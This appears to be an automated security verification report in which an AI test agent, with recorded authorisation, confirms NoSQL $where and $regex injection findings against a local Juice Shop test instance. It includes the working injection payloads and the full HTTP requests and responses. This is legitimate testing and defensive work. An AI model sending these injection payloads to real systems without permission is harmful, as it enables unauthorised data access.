# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-21 06:14 UTC · AppSec Verifier 0.1.0a1 (4ab8cbf0, 2026-12-20) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-21 06:14 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 9/9 scheduled findings started (100%) · 9/11 runs including variants
- **Undecided** 2 insufficient evidence · 2 other (by attempt)
- **Test agent** 68 model calls · 587.70s · $1.8661 at API prices
- **Technical QA** 7 model calls · 65.55s · $0.4170 at API prices
- **Presentation** 14 model calls · 185.49s · $0.7475 at API prices
- **Evidence QA** 6 model calls · 42.07s · $0.3193 at API prices

## Summary

🟥 **4 verified** · 🟥 1 verified without exploit · 🟨 4 undecided · 9 of 110 findings selected

**Confirmed by assessment severity** 1 critical · 3 high

**Shown without exploit by assessment severity** 1 high

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| NoSQL injection | 4 | 4 | 3 | 0 | 1 | 0 | 0 |
| Code injection | 3 | 3 | 1 | 0 | 2 | 0 | 0 |
| SQL injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 |
| Template injection | 1 | 1 | 0 | 0 | 1 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### NoSQL injection · 3 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-033](#t-033) · NoSQL $where injection in product review lookup and order tracking | **🟠 High → 🔴 Critical** | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-034](#t-034) · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18 | **🟠 High → 🔴 Critical** | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-062](#t-062) · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟠 High | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟨 Undecided | [T-081](#t-081) · NoSQL operator injection — routes/likeProductReviews.ts:25 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 12, where control 'baseline #1' got no answer. |

### Code injection · 1 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 Verified without exploit | [T-049](#t-049) · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23 | 🟠 High | Fresh unknown names in the declared input raised an evaluation error that names the language knows did not. |
| 🟨 Undecided | [T-008](#t-008) · Server-side eval of user profile username — routes/userProfile.ts:65 | 🔴 Critical | No proof: the test ran, but the controls stopped at step 5, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler. |
| 🟨 Undecided | [T-050](#t-050) · Stored username evaluated with eval in profile page — routes/userProfile.ts:65 | 🟠 High | Agent's assessment: Source confirms routes/userProfile.ts:65 evaluates eval() on a stored username matching #{...}, with no sanitization. |

### SQL injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-006](#t-006) · SQL injection in login authentication query — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### Template injection · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided | [T-035](#t-035) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Agent's assessment: The finding's evidenced sink (routes/userProfile.ts:90, eval of username matching #{...}) is only reachable via GET /profile, which is the sole route resolved for this finding. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-033](#t-033) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-034](#t-034) confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

## Tested findings

### NoSQL injection

<a id="t-033"></a>
#### 🟥 T-033 · NoSQL $where injection in product review lookup and order tracking

**Verified** · confidence medium · **🟠 High → 🔴 Critical**

**What the test showed:** The response followed the Verifier's fresh control values for the declared input.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-033)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-21 06:15 UTC | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 12, 17: 2 entries; true condition, steps 13, 15, 18, 20: 2 entries; false condition, steps 14, 16, 19, 21: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 4 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 5 | `GET /rest/products/1%20%7C%7C%20true/reviews` | anonymous | 200, 5198 bytes |
| 6 | `GET /rest/products/1%20%26%26%20false/reviews` | anonymous | 200, 30 bytes |
| 7 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 8 | `GET /rest/products/1%20%7C%7C%20true/reviews` | anonymous | 200, 5198 bytes |
| 9 | `GET /rest/products/1%20%26%26%20false/reviews` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28631728%3D%3D%3D631728%29/reviews` | anonymous | 200, 395 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28631728%3D%3D%3D641523%29/reviews` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28641523%21%3D%3D631728%29/reviews` | anonymous | 200, 395 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28641523%21%3D%3D641523%29/reviews` | anonymous | 200, 30 bytes |
| **17** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28631728%3D%3D%3D631728%29/reviews` | anonymous | 200, 395 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28631728%3D%3D%3D641523%29/reviews` | anonymous | 200, 30 bytes |
| … | 2 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-1.png](evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-1.png)

![Evidence image evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png](evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-2daf02f0b4f0df7b-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated request to /rest/products/:id/reviews with id='1 && (631728===631728)' (a true predicate) returned the same reviews as the baseline id=1, while id='1 && (631728===641523)' (a false predicate) returned an empty review list, despite both having a non-numeric, injected JS expression as id. A second independent predicate pair (!==) reproduced the same true/false split twice, confir…
```

**Normal request · step 12** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with plain numeric id=1
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7wsfoMFnLWeET8WQF","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"C2WYLL9kQwRkzbxat","liked":true}]}
```

**Attack · step 13** · `GET /rest/products/1%20%26%26%20%28631728%3D%3D%3D631728%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Injected id with true JS predicate (631728===631728)
⟦"status":"success","data":[{"message":"One of my favorites!"⟧: True predicate returns full review set like baseline
```

```http
GET /rest/products/1 && (631728===631728)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{⟦"status":"success","data":[{"message":"One of my favorites!"⟧,"author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7wsfoMFnLWeET8WQF","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"C2WYLL9kQwRkzbxat","liked":true}]}
```

**Attack · step 14** · `GET /rest/products/1%20%26%26%20%28631728%3D%3D%3D641523%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Injected id with false JS predicate (631728===641523)
⟦"status":"success","data":[]⟧: False predicate empties the result set
```

```http
GET /rest/products/1 && (631728===641523)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{⟦"status":"success","data":[]⟧}
```

**Control · step 15** · `GET /rest/products/1%20%26%26%20%28641523%21%3D%3D631728%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second independent true predicate (641523!==631728)
```

```http
GET /rest/products/1 && (641523!==631728)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7wsfoMFnLWeET8WQF","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"C2WYLL9kQwRkzbxat","liked":true}]}
```

**Control · step 16** · `GET /rest/products/1%20%26%26%20%28641523%21%3D%3D641523%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second independent false predicate (641523!==641523)
```

```http
GET /rest/products/1 && (641523!==641523)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 17** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline repeat
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7wsfoMFnLWeET8WQF","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"C2WYLL9kQwRkzbxat","liked":true}]}
```

**Outcome · step 18** · `GET /rest/products/1%20%26%26%20%28631728%3D%3D%3D631728%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: True predicate repeat #2 confirms stable class
```

```http
GET /rest/products/1 && (631728===631728)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7wsfoMFnLWeET8WQF","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"C2WYLL9kQwRkzbxat","liked":true}]}
```

**Control · step 19** · `GET /rest/products/1%20%26%26%20%28631728%3D%3D%3D641523%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: False predicate repeat #2
```

```http
GET /rest/products/1 && (631728===641523)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 20** · `GET /rest/products/1%20%26%26%20%28641523%21%3D%3D631728%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true predicate repeat #2
```

```http
GET /rest/products/1 && (641523!==631728)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7wsfoMFnLWeET8WQF","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"C2WYLL9kQwRkzbxat","liked":true}]}
```

**Control · step 21** · `GET /rest/products/1%20%26%26%20%28641523%21%3D%3D641523%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false predicate repeat #2
```

```http
GET /rest/products/1 && (641523!==641523)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 17 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 200, 5198 B · 200, 30 B · 200, 395 B

the agent said: "The id param is concatenated into a $where JS expression; injecting a boolean predicate via && changes result set between true and false conditions, proving code injection into the $where clause."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-033-2daf02f0b4f0df7b-exchanges.json`, `evidence/T-033-2daf02f0b4f0df7b-poc.har`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | **🟠 High → 🔴 Critical** | CWE-943 · injection | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

Cross-run key `routes/showproductreviews.ts|CWE-943`

<a id="t-034"></a>
#### 🟥 T-034 · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-21 06:18 UTC | [F-034](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-034) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 20, 25: "iqmakAEg5Y8wSHCqS"; true condition, steps 21, 23, 26, 28: "iqmakAEg5Y8wSHCqS"; false condition, steps 22, 24, 27, 29: 200, a different answer. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, The browser read neither the cited resource nor another response with a selected value that carries the finding's marker, or the page did not show it.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| 6 | `GET /rest/track-order/nonexistent-vrf5df23f90` | anonymous | 200, 67 bytes |
| 7 | `GET /rest/track-order/nonexistent-vrf5df23f90%27%20%26%26%20%28686038%3D%3D%3D686038%29%2…` | anonymous | 200, 100 bytes |
| 8 | `GET /rest/track-order/nonexistent-vrf5df23f90%27%20%26%26%20%28686038%3D%3D%3D695973%29%2…` | anonymous | 200, 100 bytes |
| 9 | `GET /rest/track-order/nonexistent-vrf5df23f90%27%20%26%26%20%28695973%21%3D%3D686038%29%2…` | anonymous | 200, 100 bytes |
| 10 | `GET /rest/track-order/nonexistent-vrf5df23f90%27%20%26%26%20%28695973%21%3D%3D695973%29%2…` | anonymous | 200, 100 bytes |
| 11 | `GET /rest/track-order/nonexistent-vrf5df23f90` | anonymous | 200, 67 bytes |
| 12 | `GET /rest/track-order/nonexistent-vrf5df23f90%27%20%26%26%20%28686038%3D%3D%3D686038%29%2…` | anonymous | 200, 100 bytes |
| 13 | `GET /rest/track-order/nonexistent-vrf5df23f90%27%20%26%26%20%28686038%3D%3D%3D695973%29%2…` | anonymous | 200, 100 bytes |
| 14 | `GET /rest/track-order/nonexistent-vrf5df23f90%27%20%26%26%20%28695973%21%3D%3D686038%29%2…` | anonymous | 200, 100 bytes |
| 15 | `GET /rest/track-order/nonexistent-vrf5df23f90%27%20%26%26%20%28695973%21%3D%3D695973%29%2…` | anonymous | 200, 100 bytes |
| 18 | `GET /rest/order-history` | admin-1 | 200, 594 bytes |
| **20** | `GET /rest/track-order/5267-74542ea6cdec6ac5` | anonymous | 200, 351 bytes |
| **21** | `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28840240%3D%3D%3D840240%29%20%…` | anonymous | 200, 351 bytes |
| **22** | `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28840240%3D%3D%3D845300%29%20%…` | anonymous | 200, 98 bytes |
| … | 8 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png](evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png)

![Evidence image evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-2.png](evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-034-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 20, which is not an exact quote from its recorded answer; the excerpt of step 21, which is not an exact quote from its recorded answer; the excerpt of step 23, which is not an exact quote from its recorded answer; the excerpt of step 25, which is not an exact quote from its recorded answer; the excerpt of step 26, which is not an exact quote from its recorded answer; the excerpt of step 28, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 20.

```text
Test agent's account: Injecting a boolean JS predicate into the track-order id parameter changes whether the real order document (identified by its _id) is returned, proving the $where clause executes attacker-controlled JavaScript rather than treating the id as literal data.
```

**Normal request · step 20** · `GET /rest/track-order/5267-74542ea6cdec6ac5` as anonymous → 200, 351 bytes

```text
Test agent: Baseline request with real order id returns the order with its database _id
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 21** · `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28840240%3D%3D%3D840240%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Same id plus an always-true injected predicate still returns the same document with its _id
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5' && (840240===840240) && 'a'=='a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 22** · `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28840240%3D%3D%3D845300%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Same id plus an always-false injected predicate returns no document; the raw injected string is echoed back with no _id
⟦{"status":"success","data":[{"orderId":"5267-74542ea6cdec6ac5' && (840240===845300) && 'a'=='a"}]}⟧: no document matched; raw injected string echoed back instead
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5' && (840240===845300) && 'a'=='a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"status":"success","data":[{"orderId":"5267-74542ea6cdec6ac5' && (840240===845300) && 'a'=='a"}]}⟧
```

**Control · step 23** · `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28845300%21%3D%3D840240%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second true predicate variant again returns the real document with its _id
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5' && (845300!==840240) && 'a'=='a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 24** · `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28845300%21%3D%3D845300%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false predicate variant again returns no matching document
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5' && (845300!==845300) && 'a'=='a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-74542ea6cdec6ac5' && (845300!==845300) && 'a'=='a"}]}
```

**Control · step 25** · `GET /rest/track-order/5267-74542ea6cdec6ac5` as anonymous → 200, 351 bytes

```text
Test agent: Repeat baseline confirms stable reference answer
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 26** · `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28840240%3D%3D%3D840240%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Repeat true predicate #1 again returns the real document
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5' && (840240===840240) && 'a'=='a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 27** · `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28840240%3D%3D%3D845300%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Repeat false predicate #1 again returns no matching document
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5' && (840240===845300) && 'a'=='a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-74542ea6cdec6ac5' && (840240===845300) && 'a'=='a"}]}
```

**Control · step 28** · `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28845300%21%3D%3D840240%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Repeat true predicate #2 again returns the real document
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5' && (845300!==840240) && 'a'=='a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Outcome · step 29** · `GET /rest/track-order/5267-74542ea6cdec6ac5%27%20%26%26%20%28845300%21%3D%3D845300%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Repeat false predicate #2 confirms the stable false-class answer
```

```http
GET /rest/track-order/5267-74542ea6cdec6ac5' && (845300!==845300) && 'a'=='a HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-74542ea6cdec6ac5' && (845300!==845300) && 'a'=='a"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 22 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   5267-74542ea6cdec6ac5' && {{predicate}} && 'a'=='a
Responses  baseline 200, 67 B · 200, 351 B; crafted 200, 100 B · 200, 351 B · 200, 98 B

the agent said: "Using a real order id as anchor, injected boolean predicates in the $where clause change whether the matching order is returned, proving predicate injection."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-034-exchanges.json`, `evidence/T-034-poc.har`, `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png`, `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-2.png` · [test details](#details-t-034)

<a id="t-062"></a>
#### 🟥 T-062 · Review update lacks ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-21 06:19 UTC | [F-062](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-062) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 5, 7: no engine error; syntax break '$regex', steps 4, 6: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **4** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **5** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **6** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **7** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |

##### Evidence images

![Evidence image evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png](evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png)

![Evidence image evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-3.png](evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-3.png)

![Evidence image evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-explanation-1.png](evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-062-f8293d146db101eb-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept.

```text
Test agent's account: Account-1 sent PATCH /rest/products/reviews with id as a {"$regex":...} object. A broken regex gave 500, a balanced one gave 200, showing id is unsanitized as a raw Mongo operator. Bodies withheld — no step shows another user's review read/modified; only the injection point is proven.
```

**Attack · step 4** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Send id as syntax-broken $regex operator object
Verifier's observation: engine error
⟦"id":{"$regex":"(vrf2e773c43f1ded3d5"}⟧: Operator object with unbalanced regex injected into id
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf2e773c43",⟦"id":{"$regex":"(vrf2e773c43f1ded3d5"}⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Send id as balanced $regex operator object
Verifier's observation: no engine error
⟦"id":{"$regex":"vrf2e773c43f1ded3d5"}⟧: Same operator type, balanced, accepted without error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf2e773c43",⟦"id":{"$regex":"vrf2e773c43f1ded3d5"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 6** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Repeat syntax-broken $regex to confirm stability
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf2e773c43","id":{"$regex":"(vrf2e773c43f1ded3d5"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Repeat balanced $regex to confirm stability
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf2e773c43","id":{"$regex":"vrf2e773c43f1ded3d5"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
